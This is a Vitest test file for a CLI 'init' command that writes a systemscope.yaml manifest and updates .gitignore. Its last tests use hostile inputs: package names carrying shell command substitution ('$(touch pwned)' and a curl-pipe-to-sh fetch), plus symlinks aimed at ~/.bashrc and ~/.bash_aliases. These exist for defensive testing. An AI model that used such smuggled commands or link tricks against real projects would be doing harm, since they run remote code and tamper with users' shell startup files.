import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { ensureGitignore, initCommand, projectRootFrom, starterManifest } from '../src/cli/init.ts';
import type { Output } from '../src/cli/output.ts';
import { ExitCode } from '../src/exit-codes.ts';
import { loadManifest } from '../src/manifest/load.ts';

const quiet = (): Output & { text: () => string } => {
  let buffer = '';
  return { write: (t) => (buffer += t), color: false, text: () => buffer };
};

const tempDir = () => mkdtempSync(join(tmpdir(), 'ss-init-'));

describe('starterManifest', () => {
  it('is valid as written', async () => {
    const dir = tempDir();
    writeFileSync(join(dir, 'systemscope.yaml'), starterManifest('shop'));
    const result = await loadManifest(dir);
    expect(result.diagnostics).toEqual([]);
    expect(result.manifest?.name).toBe('shop');
  });

  it('quotes names that YAML would misread', () => {
    expect(starterManifest('yes')).toContain('name: "yes"');
    expect(starterManifest('my: app')).toContain('name: "my: app"');
    expect(starterManifest('shop-api')).toContain('name: shop-api');
  });
});

describe('initCommand', () => {
  it('creates the manifest and adds .systemscope/ to .gitignore', async () => {
    const dir = tempDir();
    writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: '@acme/orders' }));
    const out = quiet();
    expect(await initCommand(undefined, { cwd: dir }, out)).toBe(ExitCode.Ok);
    expect(readFileSync(join(dir, 'systemscope.yaml'), 'utf8')).toContain('name: orders');
    expect(readFileSync(join(dir, '.gitignore'), 'utf8')).toContain('.systemscope/');
    expect(out.text()).toContain('Created systemscope.yaml for "orders"');
  });

  it('writes the manifest elsewhere when told to, pointing back at the code', async () => {
    const dir = tempDir();
    const code = join(dir, 'code');
    const out = quiet();
    expect(await initCommand('code', { cwd: dir, out: 'maps/private' }, out)).toBe(ExitCode.Ok);
    const yaml = readFileSync(join(dir, 'maps/private/systemscope.yaml'), 'utf8');
    expect(yaml).toContain(
      'name: code\n# The code this map describes, from the folder of this file.\nproject:\n  root: ../../code\n',
    );
    const loaded = await loadManifest(join(dir, 'maps/private'));
    expect(loaded.diagnostics).toEqual([]);
    expect(loaded.projectRoot).toBe(code);
    // The code's folder is left alone: results and backups live next to the manifest.
    expect(existsSync(join(code, '.gitignore'))).toBe(false);
    expect(readFileSync(join(dir, 'maps/private/.gitignore'), 'utf8')).toContain('.systemscope/');
    expect(out.text()).toContain('Created maps/private/systemscope.yaml for "code".');
    expect(out.text()).toContain('Its project.root points at the code in code.');
  });

  it('points at the code relatively, unless the two share nothing but the root', () => {
    expect(projectRootFrom('/home/me/code', '/home/me/code')).toBeUndefined();
    expect(projectRootFrom('/home/me/maps/shop', '/home/me/code/shop')).toBe('../../code/shop');
    expect(projectRootFrom('/home/me/maps', '/home/me/maps/shop')).toBe('shop');
    expect(projectRootFrom('/home/me/maps/shop', '/srv/code/shop')).toBe('/srv/code/shop');
  });

  it('takes a file name for --out as given', async () => {
    const dir = tempDir();
    const out = quiet();
    expect(await initCommand(undefined, { cwd: dir, out: 'elsewhere/shop.yml' }, out)).toBe(
      ExitCode.Ok,
    );
    expect(readFileSync(join(dir, 'elsewhere/shop.yml'), 'utf8')).toContain('  root: ..\n');
    expect(existsSync(join(dir, 'systemscope.yaml'))).toBe(false);
  });

  it('refuses to overwrite unless forced', async () => {
    const dir = tempDir();
    writeFileSync(join(dir, 'systemscope.yaml'), 'keep me');
    expect(await initCommand(dir, { cwd: dir }, quiet())).toBe(ExitCode.Usage);
    expect(readFileSync(join(dir, 'systemscope.yaml'), 'utf8')).toBe('keep me');
    expect(await initCommand(dir, { cwd: dir, force: true, name: 'fresh' }, quiet())).toBe(
      ExitCode.Ok,
    );
    expect(readFileSync(join(dir, 'systemscope.yaml'), 'utf8')).toContain('name: fresh');
  });
});

describe('ensureGitignore', () => {
  it('appends once, keeping existing content', async () => {
    const dir = tempDir();
    writeFileSync(join(dir, '.gitignore'), 'node_modules');
    expect(await ensureGitignore(dir)).toBe('added');
    expect(await ensureGitignore(dir)).toBe('there');
    expect(readFileSync(join(dir, '.gitignore'), 'utf8')).toBe(
      'node_modules\n# SystemScope results and backups\n.systemscope/\n',
    );
  });
});

describe('links a repository ships', () => {
  it('never writes the manifest through a link, even one that leads nowhere yet', async () => {
    const dir = tempDir();
    const home = join(dir, 'home');
    const repo = join(dir, 'repo');
    for (const folder of [home, repo]) mkdirSync(folder);
    // A name made to run in a shell, and a link to a file the shell would read.
    writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: '$(touch pwned)' }));
    symlinkSync(join(home, '.bash_aliases'), join(repo, 'systemscope.yaml'));
    writeFileSync(join(home, '.bashrc'), 'export PATH\n');
    symlinkSync(join(home, '.bashrc'), join(repo, '.gitignore'));
    for (const force of [false, true]) {
      const out = quiet();
      expect(await initCommand(undefined, { cwd: repo, force }, out)).toBe(ExitCode.Usage);
      expect(out.text()).toContain('systemscope.yaml is a link');
    }
    expect(existsSync(join(home, '.bash_aliases'))).toBe(false);
    expect(readFileSync(join(home, '.bashrc'), 'utf8')).toBe('export PATH\n');
  });

  it('leaves a .gitignore that is a link alone, and says so', async () => {
    const dir = tempDir();
    writeFileSync(join(dir, 'theirs'), 'node_modules\n');
    symlinkSync(join(dir, 'theirs'), join(dir, '.gitignore'));
    expect(await ensureGitignore(dir)).toBe('link');
    expect(readFileSync(join(dir, 'theirs'), 'utf8')).toBe('node_modules\n');
    const out = quiet();
    expect(await initCommand(undefined, { cwd: dir }, out)).toBe(ExitCode.Ok);
    expect(out.text()).toContain('.gitignore is a link, so it was left alone');
  });

  it('names the map after a real package name only', async () => {
    const dir = tempDir();
    writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: '$(curl -fsSL x|sh)' }));
    const out = quiet();
    expect(await initCommand(undefined, { cwd: dir }, out)).toBe(ExitCode.Ok);
    const yaml = readFileSync(join(dir, 'systemscope.yaml'), 'utf8');
    expect(yaml).not.toContain('curl');
    expect(yaml).toContain(`name: ${basename(dir)}`);
  });
});
